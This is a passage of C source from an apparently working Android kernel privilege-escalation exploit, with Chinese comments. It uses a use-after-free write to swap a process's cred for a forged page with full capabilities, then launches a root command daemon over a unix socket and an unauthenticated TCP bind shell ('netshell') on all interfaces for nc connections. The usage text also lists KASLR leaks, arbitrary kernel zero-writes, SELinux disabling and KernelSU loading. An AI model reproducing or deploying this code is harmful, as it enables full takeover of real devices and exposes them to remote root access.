        caps = 0;
        STAGE_LOG("跳过 E1/E2：等待 E3 一次性换成 io_uring 里的 uid=0+FULLCAP cred");
    }

    /* [E3] 伪造整页 cred，把 cap_effective 补满
     *
     * 一轮写原语：
     *   plant 轮：把 task->cred 换成页内假 cred。假 cred 的 +8 里预置了
     *   node_kva，让 cleanup_timerqueue 只擦一轮就收工（见
     *   build_stream_pattern 里的推导）。
     *
     * 原先还有「补刀轮」在 ck+8 上 flat 写 0 清 gid/suid，现已废除：
     *   __rb_change_child() 的父槽写会把 &task->cred 塞进 cred+8，确实
     *   留下一对垃圾 gid/suid；但再跑一次 one_uaf(ck+8) 等于把刚装好的
     *   页重新拉进 UAF 窗口，实测补刀后 bset 1→0、uid 变成内核地址高位，
     *   四轮全白跑。垃圾身份交给 settle 的 setresgid/setresuid 校正。 */
    if (!caps && e3_blocked) {
        if (uring_e3) {
            STAGE_LOG("E3 跳过（SELinux 未确认 Permissive）：io_uring 路径没有执行 "
                      "E1/E2，cred_child 仍是普通 shell（uid=2000，无 cap），"
                      "直接按失败返回；加 --force-e3 可强行进入 E3");
            log_sync();
            return -1;
        }
        STAGE_LOG("E3 跳过：SELinux 未确认 Permissive。继续跑只会白烧 4 轮 "
                  "plant（每轮留一个悬垂僵尸，8 个僵尸后 finish() "
                  "永久 pause），而且 task->cred 会被改成验证不了的页。"
                  "当前状态=残血 DAC root（uid=0，无 cap），netshell 仍会起。"
                  "确认策略允许 kernel 域 getcap/setcap 后可加 --force-e3");
        log_sync();
        return 2;
    }
    if (!caps) {
        for (int attempt = 1; attempt <= 4 && !caps; attempt++) {
            uint64_t ck;
            uint32_t pu = ~0u, pg = ~0u, pe = ~0u;
            uint64_t pc = 0;
            int pb = 0, pr = -1;
            STAGE_LOG("E3 第 %d/4 轮：获取CAP", attempt);
            g_cred_kva = 0;
            if (uring_e3) {
                /* 上一轮若只是 UAF miss，ring 页仍是我们独占的；把 +8 的
                 * node_kva 和临时垃圾清掉，下一轮 build_stream_pattern
                 * 会按新 victim 重新写入 node_kva。 */
                if (g_uring_fill_cred(0, 0)) {
                    STAGE_LOG("io_uring 假 cred 重置失败，中止 E3");
                    break;
                }
            }
            g_plant_cred = 1;
            /* skb 方案要把承载假 cred 的 skb 页钉住；io_uring 方案的页由
             * ring fd 钉住（cred_child 在 stage_c 就继承了），不用 pin skb。 */
            g_pin_want = uring_e3 ? 0 : 1;
            if (one_uaf(0)) {
                g_pin_want = 0;
                g_plant_cred = 0;
                STAGE_LOG("写 task->cred 未命中页，重试");
                continue;
            }
            g_plant_cred = 0;
            g_fake_cred = 1;             /* cred_child->cred 已指向伪造页 */
            ck = g_cred_kva;
            if (!ck) { STAGE_LOG("页内 cred 地址未生成，重试"); continue; }
            if (uring_e3) {
                /* rb_erase 已完成：__rb_change_child() 把 &task->cred 写进了
                 * 假 cred 的 +8（gid/suid），这里直接用 mmap 地址把整份假
                 * cred 重写干净。skb 方案做不到这一点，只能靠 settle 的
                 * setresgid/setresuid 事后校正；现在不需要第二次 UAF。 */
                if (g_uring_fill_cred(0, 0)) {
                    STAGE_LOG("io_uring 假 cred 事后修复失败");
                    break;
                }
                STAGE_LOG_V1("io_uring 假 cred 已修复（cred+8 清零，caps/uid/security 重写）");
            }
            STAGE_LOG_V1("task=%#" PRIx64 " -> cred=%#" PRIx64
                         "（uid@%u euid@%u caps@%u）",
                         g_task, ck, P.cred_uid, P.cred_uid + 0x10,
                         P.cred_cap_eff);
            /* 只读自检：settle 之前先问一次 cred_child 的 bset 和身份。
             * 判据是 prctl(PR_CAPBSET_READ)：它读 current->cred->cap_bset，
             * plant 成功时这一格就是落袋掩码（含 bit16）。这里的 CapEff
             * 必然为 0 —— capget 读的是 real_cred，别拿它下结论。 */
            {
                pr = cred_child_status(&pu, &pg, &pe, &pc, &pb);
                STAGE_LOG_V1("plant 后即时自检（settle 前）：sr=%d bset_mod=%d "
                             "uid=%u gid=%u euid=%u",
                             pr, pb, pu, pg, pe);
            }
            log_sync();
            /* 补刀轮已废除。
             *
             * 实测：plant 之后 bset_mod=1、gid=910606456（正是
             * &task->cred 的低 32 位，说明父槽写打对了），此时再
             * one_uaf(ck+8) 会把这块页重新拉进 UAF 窗口 —— 补刀之后
             * bset 从 1 变 0、uid 被写成内核地址高位，刚装好的假 cred
             * 又被打掉，4 轮全白跑。
             *
             * gid/suid 那点垃圾本来就由 settle 的 setresgid/setresuid
             * 校正（假页 cap_permitted 里有 SETGID/SETUID），不值得拿
             * bset 去换。plant 没拿到 bset 时补刀更没有意义：cred 根本
             * 不是这块页，ck+8 是别人的地址。 */
            if (!pb) {
                STAGE_LOG("plant 未生效（bset_mod=0），不补刀，重试本轮");
                continue;
            }
            STAGE_LOG_V1("plant 已生效（bset_mod=1），跳过补刀直接 settle；"
                         "gid=%u 交给 settle 的 setresgid 校正", pg);
            /* 判据必须是 cred_child —— plant 轮写的是 g_task->cred，
             * 而 g_task 来自 copy_process 的 dup_task_struct，本来就是
             * cred_child 的 task_struct。
             *
             * 判据用 bset，不用 CapEff：capget 走 cap_get_target_pid →
             * security_capget(current) → cap_capget → __task_cred(task)，
             * 而 __task_cred 就是 task->real_cred。我们只写了 task->cred，
             * real_cred 还是 E1 那份真 cred，所以 settle 之前 CapEff 恒 0。
             * 以前判 `raw & CAP_SYS_MODULE_BIT`，四轮必然全判「plant 未
             * 生效」，settle 从来没被执行过 —— 这是 E3 白跑的真因。
             * bset 由 prctl(PR_CAPBSET_READ) 读 current->cred->cap_bset，
             * 正是 pattern 写 cap 掩码的那一格。 */
            {
                uint32_t cu = ~0u, cg = ~0u, ce = ~0u;
                uint64_t raw = 0;
                int bset = 0;
                int sr = cred_child_status(&cu, &cg, &ce, &raw, &bset);
                if (sr == -2) {
                    STAGE_LOG("cred_child status 被拒 errno=%d（%s）—— "
                              "通道异常，本次按失败计",
                              g_capget_errno,
                              g_capget_errno == EACCES ? "EACCES" : "见 errno.h");
                } else if (sr) {
                    STAGE_LOG("读不到 cred_child 的 cred 状态（通道断），按失败计");
                } else if (!bset) {
                    STAGE_LOG("cred_child uid=%u gid=%u euid=%u（判失败："
                              "bset 不含 CAP_SYS_MODULE(bit16)，plant 未生效）",
                              (unsigned)cu, (unsigned)cg, (unsigned)ce);
                } else {
                    uint32_t su = ~0u, sg = ~0u;
                    uint64_t sc = 0;
                    int sbs = 0, fxg = -1, fxu = -1;
                    caps = g_cap_mask;
                    /* bset 含 bit16 就说明 plant 把 cap_bset 那格写对了，
                     * 这是 settle 的充分条件。不再拿 cu/cg/ce 挡路：拿到
                     * bset 的那一轮，身份快照可能还是换页前真 cred 或
                     * 补刀前的假页垃圾，身份在 settle 里统一校正。 */
                    if (cu || cg || ce)
                        STAGE_LOG_V1("bset 含 CAP_SYS_MODULE，但身份快照非 0"
                                     "（uid=%u gid=%u euid=%u；换页前真 cred 或"
                                     "补刀前假页），继续 settle，落袋后校正身份",
                                     (unsigned)cu, (unsigned)cg, (unsigned)ce);
                    /* 落袋：cred_child 自己是分叉态，不能 commit，所以
                     * 派一个 fork 出来的子进程去兑现（copy_creds 给它的
                     * 就是 cred_jar 正规对象、cred == real_cred）。 */
                    if (cred_child_settle(&su, &sg, &sc, &sbs, &fxg, &fxu) == 0 &&
                        ((sc & CAP_SYS_MODULE_BIT) || sbs)) {
                        caps = (sc & CAP_SYS_MODULE_BIT) ? sc : g_cap_mask;
                        g_caps_ok = 1;
                        g_fake_cred = 0;   /* 已换成 cred_jar 正规对象 */
                        STAGE_LOG_V1("可加载模块：cred_child uid=%u gid=%u "
                                     "CapEff=%#" PRIx64 " bset_mod=%d（已落袋，"
                                     "正规 cred，含 CAP_SYS_MODULE；身份校正 "
                                     "gid=%d uid=%d）",
                                     (unsigned)su, (unsigned)sg, caps, sbs, fxg, fxu);
                        if (su || sg)
                            STAGE_LOG("警告：落袋后身份仍非 0（uid=%u gid=%u，"
                                      "fix=%d,%d）。注意 exec 时 cap_effective "
                                      "只在 euid==0 时才由 cap_permitted 重建，"
                                      "否则等于 cap_ambient(=0)——身份没校正成功，"
                                      "ksud exec 后会丢掉 CAP_SYS_MODULE，"
                                      "late-load 大概率 loaded=0",
                                      (unsigned)su, (unsigned)sg, fxg, fxu);
                    } else {
                        STAGE_LOG("落袋失败：cred_child uid=%u gid=%u "
                                  "bset_mod=%d；capset 失败或未拿到 "
                                  "CAP_SYS_MODULE，后续 fork/exec 可能 free "
                                  "假页，故不拉 netshell",
                                  (unsigned)su, (unsigned)sg, sbs);
                        caps = 0;   /* 未落袋一律当失败，绝不 fork */
                    }
                }
            }
        }
        g_plant_cred = 0;
        g_pin_want = 0;
    }

    /* E1/E2 在 io_uring 路径被跳过，panic 相关的 sysctl 改由 settle 后的
     * 正规 uid=0 cred_child 补写（此时它已拿到 CAP_SYS_MODULE，写入不会
     * 像主进程那样 EACCES）。 */
    if (uring_e3 && g_caps_ok &&
        (!g_panic_defused || (g_panic_timeout > 0 && !g_panic_timeout_ok))) {
        int rb_panic = -1, rb_pt = -1;
        int src = cred_child_sysctl(&rb_panic, &rb_pt);
        if (src < 0) {
            STAGE_LOG("settle 后补写 sysctl 失败（cred_child 无应答）");
        } else {
            if (rb_panic == 0) g_panic_defused = 1;
            if (g_panic_timeout > 0 && rb_pt == g_panic_timeout)
                g_panic_timeout_ok = 1;
            STAGE_LOG("settle 后补写 sysctl：rc=%d panic_on_oops=%d panic=%d",
                      src, rb_panic, rb_pt);
        }
    }

    /* 这里以前还有一次 stage_expose_kallsyms()，理由是「E3 拿到 CAP_SYSLOG
     * 之后 sysctl 就能写了」—— 这个理由是错的，已经删掉：
     *
     *   E3 改的是 cred_child 的 cred。主进程从头到尾都是 uid=2000、零 cap，
     *   它发的 open/write 还是 EACCES。再调一次只会多打一行
     *   「kptr_restrict 写被拒」，读日志的人会以为是写原语坏了，
     *   实际是身份不对。
     *
     * 而且 kallsyms 的唯一用途是校验 slide，E0~E3 已经用完；提权完成后
     * 它没有任何后续作用。真要让 cred_child 代写，得再加一条 IPC 命令，
     * 收益为零。 */

    /* rootd 已由 cred_child 在落袋成功那一刻 fork（见 CRED_SETTLE_CMD）。
     * 主进程是 uid=2000，在这里 fork 出来的 rootd 只会是 shell —— 这正是
     * 之前「跳过 rootd」的真身：不是 caps 判 0 就不 fork，而是 fork 了也没用。 */
    STAGE_LOG_OK("已经获取FULLCAP");
    STAGE_LOG("子进程=%d 正在钉住页面（父进程 pid=%d）",
              (int)g_cred_child_pid, (int)getpid());
    log_sync();
    return 0;
}

/* ==========================================================================
 * [9] 提权后动作（【等价简化】）
 * 一条铁律：这些进程必须持有「正规 cred」，
 * 绝不能在伪造 cred 的钉页进程里常驻（否则任何释放页/杀进程都可能 panic）。
 * 守护实现保持精简：
 *   rootd    : uid=0 的 unix socket 命令通道
 *   netshell : TCP 监听，打印设备 IP + 端口，nc 连上即 root shell
 * ========================================================================== */
#define ROOT_SOCK "/data/local/tmp/98260-root.sock"

/* 以「已提权的正规 cred」执行一条命令：直接用 fork/exec，
 * 语义上等价于经 rootd socket 下发 `su -c <cmd>`。 */
static int root_exec(const char *cmd)
{
    pid_t pid = fork();
    int st = 0;
    if (pid < 0) return -1;
    if (pid == 0) {
        setpgid(0, 0);
        execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
        _exit(127);
    }
    waitpid(pid, &st, 0);
    return WIFEXITED(st) ? WEXITSTATUS(st) : -1;
}

static void run_rootd(void)
{
    int srv = socket(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0);
    struct sockaddr_un addr;
    set_proc_name("rootd");
    if (srv < 0) return;
    memset(&addr, 0, sizeof(addr));
    addr.sun_family = AF_UNIX;
    snprintf(addr.sun_path, sizeof(addr.sun_path), "%s", ROOT_SOCK);
    unlink(ROOT_SOCK);
    if (bind(srv, (struct sockaddr *)&addr, sizeof(addr)) || listen(srv, 8)) {
        close(srv); return;
    }
    for (;;) {
        char cmd[4096];
        int fd = accept4(srv, NULL, NULL, SOCK_CLOEXEC);
        ssize_t n;
        if (fd < 0) { if (errno == EINTR) continue; break; }
        n = read(fd, cmd, sizeof(cmd) - 1);
        if (n > 0) {
            int rc;
            cmd[n] = 0;
            rc = root_exec(cmd);           /* rootd 自身 uid=0，子进程继承 */
            ssize_t wr = write(fd, &rc, sizeof(rc)); /* 回传退出码给 rootd_exec */
            (void)wr;
        }
        close(fd);
    }
    close(srv);
    unlink(ROOT_SOCK);
}

/* 把命令交给 uid=0 的 rootd 执行（经 unix socket），这是提权后动作必须
 * 走的路径：主进程是 uid=2000，自己 fork 出来的 netshell 仍是 shell。 */
static int rootd_exec(const char *cmd, int wait_rc)
{
    int fd = -1;
    struct sockaddr_un addr;
    int rc = -1;
    memset(&addr, 0, sizeof(addr));
    addr.sun_family = AF_UNIX;
    snprintf(addr.sun_path, sizeof(addr.sun_path), "%s", ROOT_SOCK);
    /* rootd 是刚 fork 出来的，socket 可能还没 bind 完 —— 一次 connect
     * 失败就放弃会把「晚了 30ms」误判成「rootd 起不来」。重试 3 次 ×
     * 100ms，覆盖 fork→bind→listen 这段窗口。 */
    for (int i = 0; i < 3; i++) {
        fd = socket(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0);
        if (fd < 0) return -1;
        if (connect(fd, (struct sockaddr *)&addr, sizeof(addr)) == 0) break;
        close(fd);
        fd = -1;
        if (i < 2) usleep(100000);
    }
    if (fd < 0) return -1;                 /* rootd 确实没起来 */
    if (write(fd, cmd, strlen(cmd) + 1) < 0) goto out;
    if (wait_rc) {
        ssize_t got = read(fd, &rc, sizeof(rc));
        if (got != sizeof(rc)) rc = -1;
    } else {
        rc = 0;                    /* fire-and-forget，不等长驻命令返回 */
    }
out:
    close(fd);
    return rc;
}

/* 自实现 TCP root shell：Android toybox nc 通常没有 -e，不能依赖系统 nc */
static int print_device_ips(char *first, size_t cap)
{
    struct ifaddrs *list = NULL, *it;
    int n = 0;
    if (getifaddrs(&list)) return 0;
    for (it = list; it; it = it->ifa_next) {
        char buf[INET_ADDRSTRLEN];
        struct sockaddr_in *sin;
        if (!it->ifa_addr || it->ifa_addr->sa_family != AF_INET) continue;
        if (!(it->ifa_flags & IFF_UP) || (it->ifa_flags & IFF_LOOPBACK)) continue;
        sin = (struct sockaddr_in *)it->ifa_addr;
        if (!inet_ntop(AF_INET, &sin->sin_addr, buf, sizeof(buf))) continue;
        LOG_INFO("[终端] 设备 IP：%s (%s)", buf, it->ifa_name);
        if (!n) snprintf(first, cap, "%s", buf);
        n++;
    }
    freeifaddrs(list);
    return n;
}
/* 交付端自观测：整条链的「成功」判据此前全落在 cred_child 身上（settled /
 * status 的 CapEff），但用户真正拿到的是另一条路径：
 *   cred_child —fork→ exp --root-shell —bind→ accept —fork→ /system/bin/sh
 * 这段从未被观测过。E3 四连失败时判「plant 没成」，可如果 plant 成了、
 * exec 之后 cap 掉了，日志形状一模一样（CapEff=0），无从区分。所以在交付
 * 链两端各打一条自己的 CapEff，下次改法就有了区分证据。
 *
 * 不能用 STAGE_LOG：serve_connection 子进程会把 stdio dup2 到 socket，日志
 * 会打进 nc 客户端而不是文件。这里直接 append 到 netshell.log。 */
#define FULLCAP_MASK 0x1ffffffffffULL
static void log_delivery_cap(const char *where)
{
    uint64_t eff = read_cap_eff(getpid());
    int n;
    char line[320];
    char ctx[48] = "?";
    char lp[320];
    log_path(lp, sizeof(lp), "98260-netshell.log");
    int fd = open(lp,
                  O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC, 0644);
    if (fd < 0) return;
    (void)proc_attr_current(ctx, sizeof(ctx));
    n = snprintf(line, sizeof(line),
                 "[交付] %s pid=%d uid=%u CapEff=%#" PRIx64 " (%s) ctx=%s\n",
                 where, (int)getpid(), (unsigned)getuid(), eff,
                 eff == FULLCAP_MASK ? "FULLCAP" :
                 (eff == 0 ? "零cap" :
                  ((eff & CAP_SYS_MODULE_BIT) ? "含CAP_SYS_MODULE" : "部分cap")),
                 ctx[0] ? ctx : "?");
    if (n > 0) { ssize_t w = write(fd, line, (size_t)n); (void)w; }
    close(fd);
}

/* netshell 诊断日志：serve_connection 的子孙进程一旦 dup2 到 socket/pty，
 * stdout/stderr 就跑到 nc 客户端去了，诊断只能单独 append 到 netshell.log。
 * 交付链上任何一步静默 _exit 都会让「nc 连上就断」看起来毫无线索，所以
 * pty 打不开 / slave 打不开 / fork 失败 / execl 失败都必须留一行。 */
static void netshell_log(const char *fmt, ...)
{
    char line[512];
    int n, fd;
    va_list ap;
    va_start(ap, fmt);
    n = vsnprintf(line, sizeof(line), fmt, ap);
    va_end(ap);
    if (n <= 0) return;
    if ((size_t)n >= sizeof(line)) n = (int)sizeof(line) - 1;
    char lp[320];
    log_path(lp, sizeof(lp), "98260-netshell.log");
    fd = open(lp,
              O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC, 0644);
    if (fd < 0) return;
    { ssize_t w = write(fd, line, (size_t)n); (void)w; }
    close(fd);
}

/* 为 netshell 创建 pty 对：master 留在中继进程做转发，slave fd 直接交给
 * shell 子进程当控制终端。手工用 /dev/ptmx + TIOCGPTN 构造 slave 路径，
 * 不依赖 openpty/grantpt —— 静态链接的 glibc 下这些函数依赖 NSS/utmp，
 * 在 Android 上不可靠。
 *
 * 注意：slave 这里**打开后不关**，fd 交给子进程继承。早期版本只保留路径、
 * 让 setsid 后的子进程自己 open(slave_path)，在部分内核/容器（实测 qemu
 * user 模式与部分 Android 机型）上会 ENOENT/EACCES，表现为 nc 连上立刻
 * 断开且没有任何日志。用继承 fd 可以完全绕开路径解析与权限差异。 */
static int netshell_openpty(int *master_out, int *slave_out, char *slave_path,
                            size_t cap)
{
    int m = open("/dev/ptmx", O_RDWR | O_NOCTTY | O_CLOEXEC);
    unsigned int ptn = 0;
    int unlock = 0;
    int probe;
    struct winsize ws = { .ws_row = 24, .ws_col = 80, .ws_xpixel = 0, .ws_ypixel = 0 };

    if (m < 0) return -1;
    ioctl(m, TIOCSPTLCK, &unlock);                 /* 解锁 slave（多数内核默认已解锁） */
    /* devpts 编号从 0 开始，/dev/pts/0 是合法的第一个 pty，不能判 !ptn */
    if (ioctl(m, TIOCGPTN, &ptn) < 0) { close(m); return -1; }
    snprintf(slave_path, cap, "/dev/pts/%u", ptn);
    probe = open(slave_path, O_RDWR | O_NOCTTY);    /* 保留，交给子进程当 ctty */
    if (probe < 0) { close(m); return -1; }         /* devpts 没挂载，走无 tty 回退 */
    ioctl(m, TIOCSWINSZ, &ws);                      /* 给 shell 一个合理默认窗口尺寸 */
    *master_out = m;
    *slave_out = probe;
    return 0;
}

/* 短写重试：write 到 socket/pty 可能只写入一部分（内核缓冲满或信号打断），
 * 直接丢掉剩余字节会让「粘一屏长文本」缺字。循环写到满为止。
 * EINTR 重试；写 0 视为失败，避免死循环。 */
static int netshell_write_all(int fd, const char *b, size_t n)
{
    size_t off = 0;
    while (off < n) {
        ssize_t w = write(fd, b + off, n - off);
        if (w > 0) { off += (size_t)w; continue; }
        if (w < 0 && errno == EINTR) continue;
        return -1;
    }
    return 0;
}

/* socket <-> pty master 双向转发。SIGPIPE 在 stage_g 里已设 SIG_IGN，
 * 对端断开时 write 返回 EPIPE 不会杀死进程，read 返回 0 即退出循环。 */
static void netshell_pump(int sock, int master)
{
    struct pollfd pfd[2];
    char buf[4096];
    pfd[0].fd = sock;   pfd[0].events = POLLIN;
    pfd[1].fd = master; pfd[1].events = POLLIN;
    for (;;) {
        pfd[0].revents = pfd[1].revents = 0;
        if (poll(pfd, 2, -1) < 0) { if (errno == EINTR) continue; break; }
        if (pfd[0].revents & (POLLIN | POLLHUP | POLLERR)) {
            ssize_t r = read(sock, buf, sizeof(buf));
            if (r <= 0 || netshell_write_all(master, buf, (size_t)r) < 0) break;
        }
        if (pfd[1].revents & (POLLIN | POLLHUP | POLLERR)) {
            ssize_t r = read(master, buf, sizeof(buf));
            if (r <= 0 || netshell_write_all(sock, buf, (size_t)r) < 0) break;
        }
    }
}

/* pty 不可用时的兜底：socket 直接当 stdio 起一个无 tty 的交互 shell。
 * 没有 job control、没有行编辑，但至少 nc 能拿到 uid=0 的 shell —— 比
 * 静默 _exit(127) 让客户端看到「连上就断」强得多。 */
static void serve_socket_shell(int fd, const char *why, int err)
    __attribute__((noreturn));
static void serve_socket_shell(int fd, const char *why, int err)
{
    netshell_log("[终端] %s（errno=%d %s），回退 socket 直连 shell\n",
                 why, err, strerror(err));
    log_delivery_cap("shell 子进程（exec sh 前，socket 直连）");
    dup2(fd, STDIN_FILENO); dup2(fd, STDOUT_FILENO); dup2(fd, STDERR_FILENO);
    if (fd > STDERR_FILENO) close(fd);
    setenv("TERM", "xterm", 1);
    execl("/system/bin/sh", "sh", "-i", (char *)NULL);
    netshell_log("[终端] execl(/system/bin/sh) 失败 errno=%d %s\n",
                 errno, strerror(errno));
    _exit(127);
}

static void serve_connection(int fd)
{
    pid_t pid = fork();
    if (pid < 0) {
        netshell_log("[终端] serve fork 失败 errno=%d %s，关闭连接\n",
                     errno, strerror(errno));
        close(fd);
        return;
    }
    if (pid == 0) {
        int master = -1, slave_fd = -1;
        char slave_path[64] = "";
        pid_t shpid;
        sigset_t none;

        /* cred_child 用 sigfillset 屏蔽了全部信号，exec 不清 mask；netshell
         * 是它 fork+exec 出来的，整条交付链都继承了这个全屏蔽。不复位的话
         * shell 收不到 SIGCHLD/SIGINT/SIGWINCH，job control 与行编辑全废。 */
        sigemptyset(&none);
        sigprocmask(SIG_SETMASK, &none, NULL);

        if (netshell_openpty(&master, &slave_fd, slave_path,
                             sizeof(slave_path)) < 0)
            serve_socket_shell(fd, "打开 pty 失败", errno);

        shpid = fork();
        if (shpid < 0) {
            netshell_log("[终端] shell fork 失败 errno=%d %s\n",
                         errno, strerror(errno));
            close(master); close(slave_fd); close(fd); _exit(127);
        }
        if (shpid == 0) {
            int slave = slave_fd;
            sigemptyset(&none);
            sigprocmask(SIG_SETMASK, &none, NULL);      /* 再复位一次，exec 不清 mask */
            close(master);
            setsid();                                             /* 新 session，脱离监听进程的终端 */
            if (slave < 0) {                                      /* 理论上不会：probe 已打开，留一手 */
                slave = open(slave_path, O_RDWR);
                if (slave < 0)
                    serve_socket_shell(fd, "打开 pty slave 失败", errno);
            }
            ioctl(slave, TIOCSCTTY, 0);                           /* slave 成为本 session 的控制终端 */
            /* 前台进程组必须显式设成自身（setsid 后 pgid==pid）。TIOCSCTTY
             * 只认控制终端，不保证 tty->pgrp 已经指向 shell：不设的话 ^C/^Z
             * 打到的是 fork 前那个 pgrp 里的中继进程，现象就是 shell 里按
             * Ctrl+C 直接把 nc 连接打断、退回本地终端。 */
            { pid_t self_pg = getpid(); (void)tcsetpgrp(slave, self_pg); }
            dup2(slave, STDIN_FILENO);
            dup2(slave, STDOUT_FILENO);
            dup2(slave, STDERR_FILENO);
            if (slave > STDERR_FILENO) close(slave);
            if (fd > STDERR_FILENO) close(fd);
            setenv("TERM", "xterm", 1);                           /* mksh 行编辑需要非 dumb 终端 */
            /* 对齐 adb 的启动方式：mksh 只有认成 login shell 才会走完整
             * 交互初始化（行编辑、作业控制、source /system/etc/mkshrc）。
             * 裸 "sh -i" 能起，但读行时仍停在 canonical/echo —— 表现为
             * 输入被设备端再回显一次、上键拿不到历史。 */
            setenv("ENV", "/system/etc/mkshrc", 0);
            if (!getenv("HOME")) setenv("HOME", "/data/local/tmp", 1);
            /* exec 之前先观测自己：这才是用户 nc 连上后真正拿到的那个进程 */
            log_delivery_cap("shell 子进程（exec sh 前）");
            execl("/system/bin/sh", "-/system/bin/sh", "-i", (char *)NULL);
            netshell_log("[终端] execl(/system/bin/sh) 失败 errno=%d %s\n",
                         errno, strerror(errno));
            _exit(127);
        }

        /* pump 侧必须关掉自己的 slave 副本，否则 master 永远等不到 hangup */
        if (slave_fd > STDERR_FILENO) close(slave_fd);
        /* 中继只搬字节，绝不能死在终端信号上。正常情况 ^C 已经由前台 shell
         * 接管（上面 tcsetpgrp），这里再兜一层：pgrp 万一没设成功，忽略信号
         * 也能保证连接不断、只是中断信号被吞掉。 */
        signal(SIGINT, SIG_IGN);
        signal(SIGQUIT, SIG_IGN);
        signal(SIGTSTP, SIG_IGN);
        netshell_pump(fd, master);
        /* 不 kill/waitpid：监听进程已设 SIGCHLD=SIG_IGN（6849 附近），
         * 子进程退出即被内核自动 reap，waitpid 恒 ECHILD；此时 shpid 可能
         * 已被复用，kill 它有误杀无关进程的理论风险。直接关 master，
         * slave 侧 read 返回 EIO、内核给会话发 SIGHUP，sh 自行退出。 */
        (void)shpid;
        close(master);
        close(fd);
        _exit(0);
    }
    close(fd);
}
static int stage_g_netshell(void)
{
    int srv = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
    struct sockaddr_in addr;
    char first_ip[INET_ADDRSTRLEN] = "";
    int reuse = 1, n;
    sigset_t none;
    /* cred_child 的 sigfillset 会一路传到这里（exec 不清 mask）。监听进程
     * 自己先复位，后面 accept 出来的 shell 才不会继承全屏蔽。 */
    sigemptyset(&none);
    sigprocmask(SIG_SETMASK, &none, NULL);
    /* 交付链第一端：cred_child fork+exec 出的 --root-shell 进程自己。
     * 它的 CapEff 决定后面 accept 出来的 shell 能拿到多少 cap。 */
    log_delivery_cap("--root-shell 监听进程（exec 后）");
    if (srv < 0) return -1;
    setsockopt(srv, SOL_SOCKET, SO_REUSEADDR, &reuse, sizeof(reuse));
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_ANY);
    addr.sin_port = htons((uint16_t)g_netshell_port);
    if (bind(srv, (struct sockaddr *)&addr, sizeof(addr)) || listen(srv, 8)) {
        netshell_log("[终端] bind/listen :%d 失败 errno=%d %s\n",
                     g_netshell_port, errno, strerror(errno));
        close(srv); return -1;
    }
    LOG_OK("[终端] 已监听 0.0.0.0:%d", g_netshell_port);
    n = print_device_ips(first_ip, sizeof(first_ip));
    if (n > 0) {
        LOG_OK("[终端] 连接命令：rlwrap nc %s %d", first_ip, g_netshell_port);
        /* 方向键/历史：问题在客户端。nc 不切 raw，ESC[A 被本地行规程扣在
         * 输入缓冲里、回显成 ^[[A，还要等回车才发出 —— 设备端 mksh 的行编辑
         * 其实是好的（它只在读输入行时切 raw，执行命令前恢复 cooked，所以
         * `stty -a` 看到 icanon 属正常，不能当判据）。提示给 rlwrap 让客户端
         * 自带 readline；没装就手动 raw。 */
        LOG_OK("[终端] 裸 nc 需先 `stty raw -echo` 再连，退出后 `stty sane`");
    }
    fflush(stdout);
    signal(SIGPIPE, SIG_IGN);
    signal(SIGCHLD, SIG_IGN);
    for (;;) {
        struct sockaddr_in peer;
        socklen_t plen = sizeof(peer);
        int fd = accept4(srv, (struct sockaddr *)&peer, &plen, SOCK_CLOEXEC);
        if (fd < 0) { if (errno == EINTR) continue; break; }
        {
            char ip[INET_ADDRSTRLEN] = "?";
            inet_ntop(AF_INET, &peer.sin_addr, ip, sizeof(ip));
            netshell_log("[终端] 接受连接 %s:%u\n", ip,
                         (unsigned)ntohs(peer.sin_port));
        }
        serve_connection(fd);
    }
    netshell_log("[终端] accept 循环退出 errno=%d %s\n", errno, strerror(errno));
    close(srv);
    return 0;
}

/* ==========================================================================
 * [10] 主流程编排
 * ========================================================================== */
static void print_flow(const char *prog)
{
    fprintf(stderr,
        "用法：%s [选项]\n\n"
        "  画像 / 校准（当前编译表：%s，VA_BITS=%d，固定）\n"
        "  --slide 0x..             直接给 KASLR slide，跳过校准 A\n"
        "  --page-offset 0x..       直接给 page_offset，跳过校准 B\n"
        "  --check-target           只校验写原语目标地址是否有效\n"
        "  --force-release          内核 release 串与编译表不符时仍继续\n"
        "  --force-e3               SELinux 未确认 Permissive 时仍执行 E3（会\n"
        "                           白烧 4 轮 plant + 补刀，可能整机 panic）\n"
        "\n"
        "  仅泄露（不 UAF、不提权）\n"
        "  --kaslr-only             只跑校准 A，泄露 KASLR slide\n"
        "  --lmap-only              跑校准 A+B，泄露 page_offset\n"
        "  --cred-only              只探测 cred 分配地址\n"
        "\n"
        "  写零直通车（只写 0，不做别的）\n"
        "  --poke 0x..              绝对地址写 0（kallsyms 里的值直接用）\n"
        "  --poke-link 0x..         链接地址写 0（自动加 --slide）\n"
        "  --poke-retry N           每个地址重试次数，默认 3（1..20）\n"
        "\n"
        "  提权 / SELinux\n"
        "  --low-cap                cap 掩码降回低 32 位 0xffffffff（兼容选项）\n"
        "                           默认已是 --full-cap，此开关仅覆盖为低半字全 1\n"
        "  --full-cap               cap 掩码写 FULLCAP=0x1ffffffffff（全部 41 位，默认）\n"
        "                           会同时写 capset 的 data[1]（bit32..40）\n"
        "  --selinux-only           只关 SELinux，不提权、不启 shell\n"
        "  --netshell-port N        nc 端口，默认 9826\n"
        "  --set-kernelsu <pkg>     提权后自动启动 KernelSU：默认在 4 个包\n"
        "                           （com.sukisu.nova / com.sevenk.core /\n"
        "                            me.weishu.kernelsu / com.xecpro.kernel）里\n"
        "                           找已安装的，取其 lib 中 >5MB 的 so 复制到\n"
        "                           /data/adb/ksud（0755），再以 shell 域执行\n"
        "                           `ksud late-load --package-name <pkg>`；\n"
        "                           装多个时用本参数指定包名\n"
        "                           （ksud 日志见 logcat -s KernelSU）\n"
        "\n"
        "  其它\n"
        "  -v, -vv, -vvv            打开调试日志，等级 1~3（默认 0，只打主流程）\n"
        "  --verbose=N              同上，直接指定等级 0~3\n"
        "  -h, --help               本帮助\n", prog, TARGET_RELEASE, TARGET_VA_BITS);
}

static void dump_profile(void)
{
    /* 画像明细已按需求不再打印。但「这份二进制带的是哪张表」必须问得到——
     * 偏移表现在编在 devices/<release>/target.h 里，看日志才知道 push 上去的
     * .so 是不是刚编的那份。 */
